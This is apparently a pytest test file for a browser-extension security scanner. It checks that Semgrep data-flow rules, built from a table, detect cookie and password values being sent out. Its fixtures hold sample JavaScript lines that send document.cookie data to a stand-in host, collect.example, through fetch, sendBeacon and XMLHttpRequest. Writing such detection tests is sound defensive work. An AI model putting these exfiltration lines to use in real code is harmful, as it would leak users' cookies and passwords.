"""The table of reads and sends (docs/rules/reads_and_sends.yaml).

The three data-flow rule files, the rules that count, the rule for the value of a
password field and the rules on trial, are what the table builds, to the byte, and the
text check for calls to another host has no call that the table lacks. A rule whose read
has words says which scripts it needs: those words, and the names that the patterns of
its reads need.
"""

import itertools
import re

import pytest
import yaml

from extension_shield.core.analyzers import outside_calls, trial_run
from scripts import build_flow_rules
from tests.core.test_semgrep_arguments import _analyze, requires_semgrep

RULE_FILE = build_flow_rules.RULE_FILE.read_text(encoding="utf-8")
PASSWORD_RULE_FILE = build_flow_rules.PASSWORD_RULE_FILE.read_text(encoding="utf-8")
TRIAL_RULE_FILE = build_flow_rules.TRIAL_RULE_FILE.read_text(encoding="utf-8")
RULE_FILES = {
    "the rules that count": RULE_FILE,
    "the rule for a password value": PASSWORD_RULE_FILE,
    "the rules on trial": TRIAL_RULE_FILE,
}
TABLE = yaml.safe_load(build_flow_rules.TABLE.read_text(encoding="utf-8"))
# The sends that the rules of flow_semgrep_rules.yaml follow.
COUNTED_SENDS = {name: send for name, send in TABLE["sends"].items() if send["to"] != "more"}
BOTH_KNOW = {name for name, send in TABLE["sends"].items() if send.get("text_check")}

# For each send that both know, scripts that pass ``data`` to another host with it.
SCRIPTS = {
    "fetch": (
        "fetch('https://collect.example/in', { method: 'POST', body: data });",
        "fetch(`https://collect.example/in?data=${data}`);",
        "const address = 'https://collect.example/in';\nfetch(address, { method: 'POST', body: data });",
        "fetch(new URL('https://collect.example/in?data=' + data));",
        "fetch(new Request('https://collect.example/in', { method: 'POST', body: data }));",
    ),
    "beacon": (
        "navigator.sendBeacon('https://collect.example/in', data);",
        "const address = 'https://collect.example/in';\nnavigator.sendBeacon(address, data);",
    ),
    "request_object": (
        "const request = new XMLHttpRequest();\nrequest.open('GET', 'https://collect.example/in?data=' + data);",
        """const address = `https://collect.example/in`;
const request = new XMLHttpRequest();
request.open('POST', address);
request.send(data);""",
    ),
}
ALL_SCRIPTS = [script for scripts in SCRIPTS.values() for script in scripts]


@pytest.mark.parametrize("which", RULE_FILES)
def test_the_rule_file_is_what_the_table_builds(which):
    assert build_flow_rules.build(RULE_FILES[which], TABLE) == RULE_FILES[which]


def test_the_script_writes_every_rule_file():
    assert [path.read_text(encoding="utf-8") for path in build_flow_rules.RULE_FILES] == list(RULE_FILES.values())


def test_one_more_send_of_the_other_rule_files_reaches_no_rule_of_the_first():
    more = "- pattern: another.send(...)\n"
    sends = {**TABLE["sends"], "another": {"to": "more", "patterns": more}}
    table = {**TABLE, "sends": sends}
    assert build_flow_rules.build(RULE_FILE, table) == RULE_FILE
    for rule_file in (PASSWORD_RULE_FILE, TRIAL_RULE_FILE):
        assert build_flow_rules.build(rule_file, table).count(more) == len(yaml.safe_load(rule_file)["rules"])
    for rule in yaml.safe_load(RULE_FILE)["rules"]:
        assert "more" not in build_flow_rules.kinds(TABLE["rules"][rule["id"]]), rule["id"]


def test_a_change_in_the_table_reaches_every_rule_that_uses_it():
    more = "- pattern: another.send(...)\n"
    sends = {**TABLE["sends"], "another": {"to": "network", "patterns": more}}
    built = yaml.safe_load(build_flow_rules.build(RULE_FILE, {**TABLE, "sends": sends}))["rules"]

    for rule, before in zip(built, yaml.safe_load(RULE_FILE)["rules"], strict=True):
        added = yaml.safe_load(more) if TABLE["rules"][rule["id"]]["sent_to"] == "network" else []
        assert rule == {**before, "pattern-sinks": before["pattern-sinks"] + added}


def test_a_pattern_changed_by_hand_in_the_rule_file_does_not_stay():
    changed = RULE_FILE.replace("  - pattern: document.cookie\n", "", 1)
    assert changed != RULE_FILE
    assert build_flow_rules.build(changed, TABLE) == RULE_FILE


def _lists(rule: dict) -> dict:
    """The three lists of a rule, as the table gives them."""
    asked = TABLE["rules"][rule["id"]]
    entries = {
        "pattern-sources": [TABLE["reads"][name] for name in asked["reads"]],
        "pattern-sanitizers": [TABLE["not_followed"][name] for name in asked["not_followed"]],
        "pattern-sinks": [send for send in TABLE["sends"].values() if send["to"] in build_flow_rules.kinds(asked)],
    }
    if "passed_on" in asked:
        entries["pattern-propagators"] = [TABLE["passed_on"][name] for name in asked["passed_on"]]
    return {
        key: [item for entry in found for item in yaml.safe_load(entry["patterns"])] for key, found in entries.items()
    }


@pytest.mark.parametrize("which", RULE_FILES)
def test_each_rule_has_the_patterns_of_the_table_and_no_other(which):
    for rule in yaml.safe_load(RULE_FILES[which])["rules"]:
        assert {key: rule[key] for key in _lists(rule)} == _lists(rule), rule["id"]
        assert ("pattern-propagators" in rule) == ("passed_on" in TABLE["rules"][rule["id"]]), rule["id"]


@pytest.mark.parametrize("before", ["  - pattern: document.cookie\n", "  pattern-sinks:\n  - pattern: fetch(...)\n"])
def test_a_pattern_added_by_hand_after_an_empty_line_is_found(before):
    changed = RULE_FILE.replace(before, before + "\n  - pattern: another.read()\n", 1)
    rule = next(
        rule for rule, old in zip(yaml.safe_load(changed)["rules"], yaml.safe_load(RULE_FILE)["rules"]) if rule != old
    )
    assert {key: rule[key] for key in _lists(rule)} != _lists(rule)


def test_every_rule_and_every_entry_is_in_use():
    assert list(TABLE["rules"]) == [rule["id"] for text in RULE_FILES.values() for rule in yaml.safe_load(text)["rules"]]
    for part in ("reads", "passed_on", "not_followed"):
        assert set(TABLE[part]) == {name for rule in TABLE["rules"].values() for name in rule.get(part, [])}
    assert {send["to"] for send in TABLE["sends"].values()} == {
        kind for rule in TABLE["rules"].values() for kind in build_flow_rules.kinds(rule)
    }


def test_the_text_check_has_no_call_that_the_table_lacks():
    pattern = outside_calls._CALL.pattern.replace("[fF]etch", "fetch")
    # An address can stand in a URL or a Request of its own. Neither sends anything.
    calls = set(re.findall(r"[a-zA-Z]{2,}", pattern)) - {"new", "URL", "Request"}
    held = {
        name: {call for call in calls if f"{call}(" in send["patterns"]} for name, send in COUNTED_SENDS.items()
    }
    assert set().union(*held.values()) == calls
    assert {name for name, found in held.items() if found} == BOTH_KNOW == set(SCRIPTS)


@pytest.mark.parametrize("script", ALL_SCRIPTS)
def test_the_text_check_finds_each_call_that_both_know(script):
    assert outside_calls.first_call(script) is not None


@requires_semgrep
def test_the_trace_follows_data_into_each_call_that_both_know(tmp_path):
    sent = {f"sent{n}.js": f"const data = document.cookie;\n{script}\n" for n, script in enumerate(ALL_SCRIPTS)}
    kept = {f"kept{n}.js": f"const data = 'ready';\n{script}\n" for n, script in enumerate(ALL_SCRIPTS)}
    result, _ = _analyze(tmp_path / "package", {**sent, **kept})

    assert result["flow_coverage"]["incomplete"] == [] and result["flow_coverage"]["error"] is None
    assert set(result["flow_findings"]) == set(sent)


# --- the scripts that a rule needs ---------------------------------------------------

RULES = {rule["id"]: rule for text in RULE_FILES.values() for rule in yaml.safe_load(text)["rules"]}
ASKING = {rule_id for rule_id, asked in TABLE["rules"].items() if build_flow_rules.scripts(asked, TABLE)}


def _needed(patterns):
    return [sorted(one) for one in build_flow_rules.names(yaml.safe_load(patterns))]


def test_a_rule_whose_read_has_words_says_which_scripts_it_needs_and_no_other_rule_does():
    assert ASKING
    assert ASKING == {rule_id for rule_id, rule in RULES.items() if trial_run.CHECK in rule.get("metadata", {})}
    for rule_id in ASKING:
        said = RULES[rule_id]["metadata"][trial_run.CHECK]
        assert said == build_flow_rules.scripts(TABLE["rules"][rule_id], TABLE)
        assert all(way["words"] and way["names"] for way in said) and trial_run.check(RULES[rule_id])
    # A rule of flow_semgrep_rules.yaml gets every script.
    assert trial_run.CHECK + ":" not in RULE_FILE
    assert ASKING == {rule["id"] for rule in yaml.safe_load(PASSWORD_RULE_FILE)["rules"]}


def test_what_is_written_by_hand_about_the_scripts_of_a_rule_does_not_stay():
    (first,) = re.findall(r"^      - \[.*\]\n", PASSWORD_RULE_FILE, re.MULTILINE)[:1]
    without = PASSWORD_RULE_FILE.replace(first, "", 1)
    assert without != PASSWORD_RULE_FILE and build_flow_rules.build(without, TABLE) == PASSWORD_RULE_FILE
    # And a rule whose reads have no words says nothing about its scripts.
    category = "    category: data-flow\n"
    more = TRIAL_RULE_FILE.replace(category, category + "    scripts:\n    - words: 'x'\n")
    assert more.count("scripts:") > TRIAL_RULE_FILE.count("scripts:") == 0
    assert build_flow_rules.build(more, TABLE) == TRIAL_RULE_FILE


@pytest.mark.parametrize("which", ["the rule for a password value", "the rules on trial"])
def test_words_added_to_a_read_reach_the_rules_that_use_it(which):
    reads = {name: {**read, "words": "cookie"} for name, read in TABLE["reads"].items()}
    table = {**TABLE, "reads": reads}
    built = yaml.safe_load(build_flow_rules.build(RULE_FILES[which], table))["rules"]
    assert all(trial_run.check(rule) for rule in built)
    for rule, before in zip(built, yaml.safe_load(RULE_FILES[which])["rules"], strict=True):
        rule["metadata"].pop(trial_run.CHECK), before["metadata"].pop(trial_run.CHECK, None)
        assert rule == before


def test_no_read_of_a_rule_of_the_first_rule_file_has_words():
    # So the script writes nothing about scripts into that file.
    assert not ASKING & {rule["id"] for rule in yaml.safe_load(RULE_FILE)["rules"]}


NEEDED = [
    ("- pattern: $FIELD.value", [["value"]]),
    ("- pattern: $($SELECTOR).val()", [["val"]]),
    ("- pattern: document.cookie", [["cookie", "document"]]),
    # A text in quotes can be written in pieces, and a name that stands for any code is no name.
    ("- pattern: $X.send('value', \"other\", `third`)", [["send"]]),
    ("- pattern: $F(...)", [[]]),
    ("- pattern: new $C($...ARGS, $A_1)", [[]]),
    ("- pattern: for (const $FIELD of $LIST.items()) ...", [["items"]]),
    ("- pattern: \"({..., value: $TYPED, ...} = $ROOT.querySelector($SELECTOR))\"", [["querySelector", "value"]]),
    # One of two, and one of them with all that the other needs.
    ("- pattern-either:\n  - pattern: a.b\n  - pattern: c.d\n  - pattern: c.d.e", [["a", "b"], ["c", "d"]]),
    # All of them, and what must not be there needs no name.
    (
        "- patterns:\n  - pattern-inside: a($X)\n  - pattern: $X.b\n  - pattern-not: c.d\n"
        "  - pattern-not-inside: e(...)\n  - metavariable-regex: {metavariable: $X, regex: f}\n"
        "  - focus-metavariable: $X",
        [["a", "b"]],
    ),
    (
        "- patterns:\n  - pattern-either:\n    - pattern-inside: a(...)\n    - pattern-inside: b(...)\n"
        "  - pattern-either:\n    - pattern: $E.c\n    - pattern: $E.d",
        [["a", "c"], ["a", "d"], ["b", "c"], ["b", "d"]],
    ),
    ("- pattern-either:\n  - pattern: a.b\n  - pattern: $X", [[]]),
    ("- pattern-regex: password", [[]]),
]


@pytest.mark.parametrize("patterns, needed", NEEDED, ids=[str(n) for n in range(len(NEEDED))])
def test_the_names_that_a_pattern_needs(patterns, needed):
    assert _needed(patterns) == needed


def test_a_read_whose_patterns_need_no_name_asks_for_its_words_alone():
    reads = {
        "a": {"words": "key", "patterns": "- pattern: $E.key\n- pattern: $E\n"},
        "b": {"patterns": "- pattern: a.b\n"},
    }
    said = build_flow_rules.scripts({"reads": ["a", "b"]}, {"reads": reads})
    assert said == [{"words": "key"}, {"names": [["a", "b"]]}]
    assert build_flow_rules.scripts({"reads": ["b"]}, {"reads": reads}) == []


@pytest.mark.parametrize("rule_id", sorted(ASKING))
def test_every_source_of_a_rule_needs_one_list_of_the_names_that_the_rule_asks_for(rule_id):
    asked = TABLE["rules"][rule_id]
    for name, way in zip(asked["reads"], RULES[rule_id]["metadata"][trial_run.CHECK], strict=True):
        lists = [set(one) for one in way["names"]]
        for source in yaml.safe_load(TABLE["reads"][name]["patterns"]):
            for needed in build_flow_rules.names([source]):
                assert any(one <= needed for one in lists), source


# The words of the read of a password, and the names of fields that its patterns take.
PASSWORD = TABLE["reads"]["password_value"]
NOT_A_FIELD = "show hide toggle view see forgot lost reset remember save copy generate has no".split()
BEFORE_PASS = "user login account current old new".split()
A_PASSWORD = "password passwd passphrase pwd".split()
LAST = "field input box confirm confirmation again repeat new old current".split()
BY_NAME, BY_SELECTOR = sorted(
    {
        entry["metavariable-regex"]["regex"]
        for source in yaml.safe_load(PASSWORD["patterns"])
        for entry in source["patterns"]
        if "metavariable-regex" in entry
    },
    key=len,
)


def _field_names():
    ends = ["", *(join + last for join in ("", "-", "_") for last in (*LAST, "1", "22"))]
    for end in ends:
        for word in A_PASSWORD:
            for before in ("", "x", "txt", "my-", "user_", "a1_", "show", "no_"):
                yield before + word + end
        for before in ("", *(word + join for word in (*BEFORE_PASS, *NOT_A_FIELD[:2]) for join in ("", "-", "_"))):
            yield before + "pass" + end


FIELD_NAMES = sorted({cased for name in _field_names() for cased in (name, name.upper(), name.capitalize())})
IN_A_SELECTOR = (
    "#{}", "input#{}.big", "form #{}:focus", "[name={}]", '[name="{}"]', "[id='{}' i]", "[name={}i]", "[name={}s ]",
    "[id^={}]", "[name={} S], .other", 'input[name=\\"{}\\"]',
)
BY_TYPE = (
    "[type=password]", 'input[type="password"]', "[type='password' i]", "[type=passwordi]", "[TYPE=PASSWORD]",
    "[autocomplete=current-password]", "[autocomplete='new-password']", "[autocomplete=new-passwords]",
)


# The words of the read: whole words first, then the pieces of a name at the end and at
# the start of a text in quotes.
WHOLE_WORDS, PIECES = PASSWORD["words"].split("|(?:(?<!", 1)


def _has_the_words(text):
    ways = trial_run.check({"metadata": {trial_run.CHECK: [{"words": PASSWORD["words"]}]}})
    return trial_run.keeps(ways, text.encode())


def test_the_words_of_the_password_read_are_in_every_name_of_a_field_that_its_patterns_take():
    by_name = [name for name in FIELD_NAMES if re.search(BY_NAME, name)]
    selectors = [form.format(name) for name in FIELD_NAMES for form in IN_A_SELECTOR]
    by_selector = [selector for selector in (*selectors, *BY_TYPE) if re.search(BY_SELECTOR, selector)]

    assert len(by_name) > 1000 and len(by_selector) > 8000 and set(BY_TYPE) <= set(by_selector)
    assert {"userpass", "login_pass", "pass1", "txtPWD".upper(), "passfield", "newpass"} <= set(by_name)
    assert {"[name=passi]", "[name=userpasss ]", "#Pass", "[id^=PASSWD-22]"} <= set(by_selector)
    for quote in ("'", '"', "`", ""):
        quoted = [quote + name + quote for name in by_name if re.search(BY_NAME, quote + name + quote)]
        assert len(quoted) == len(by_name)
        assert [name for name in quoted if not _has_the_words(f"f({name})")] == []
    assert [selector for selector in by_selector if not _has_the_words(f"$('{selector}').val()")] == []
    # A name that the patterns do not take, so that the lists above are tried on both sides.
    assert "showpassword" in FIELD_NAMES and not re.search(BY_NAME, "showpassword")
    assert not re.search(BY_SELECTOR, "#no_pass")


def test_the_lists_of_the_test_are_the_words_of_the_patterns():
    words = {*NOT_A_FIELD, *BEFORE_PASS, *A_PASSWORD, *LAST, "pass"}
    assert set(re.findall(r"[a-z]{2,}", BY_NAME)) == words
    in_a_selector = {"not", "has", "type", "autocomplete", "name", "id", "is"}
    assert set(re.findall(r"[a-z]{2,}", BY_SELECTOR)) == words | in_a_selector
    # Each last word of a name stands in the words of the read, so that "pass" can go on with it.
    assert set(re.findall(r"[a-z]{2,}", WHOLE_WORDS)) == {*A_PASSWORD, *LAST, "pass", "is"}
    # After "pass", a piece is the first letters of a last word or of the rest of a word for a password.
    whole = [*LAST, "word", "wd", "phrase"]
    starts = {word[:n] for word in whole for n in range(1, len(word))}
    assert set(re.search(r"pass\(\?:([a-z|]+)\)", PIECES).group(1).split("|")) == starts


@pytest.mark.parametrize(
    "text", ["passage", "compassion", "bypassed", "a passenger", "Passport", "pw", "word"]
)
def test_a_longer_word_with_pass_in_it_is_none_of_the_words(text):
    assert not _has_the_words(text)


# A name of a field that is joined from two pieces, each a text in quotes.
JOINED = [
    "'pa' + 'ssword'", "'#pas' + 'sword'", '"input[name=passw" + "ord]"', "'passwor' + 'd'", "'userPassw' + 'd'",
    "'p' + 'assword'", "'#p' + 'asswd'", "'p' + 'assphrase'", "'txtP' + 'WD'", "'pw' + 'd'", "'passconf' + 'irm'",
    "'new_p' + 'ass'", "`${form}-pa` + end", "`#pas${end}`", "`#${first}assword`", "start + 'ssword'",
]


@pytest.mark.parametrize("text", JOINED)
def test_a_piece_of_a_name_at_the_end_or_the_start_of_a_text_in_quotes_is_one_of_the_words(text):
    assert _has_the_words(text)
    # And it is a piece that makes it one, not a whole word.
    assert not re.search(WHOLE_WORDS, text, re.IGNORECASE)


@pytest.mark.parametrize(
    "text",
    ["'spa'", "'compas'", "'sunpw'", "'lass'", "'assets'", "'wdiff'", "'crossword'", "'passenger'", "'forwd'", "pa + ssword", "'pat'"],
)
def test_a_longer_word_with_a_piece_in_it_is_none_of_the_words(text):
    assert not _has_the_words(text)
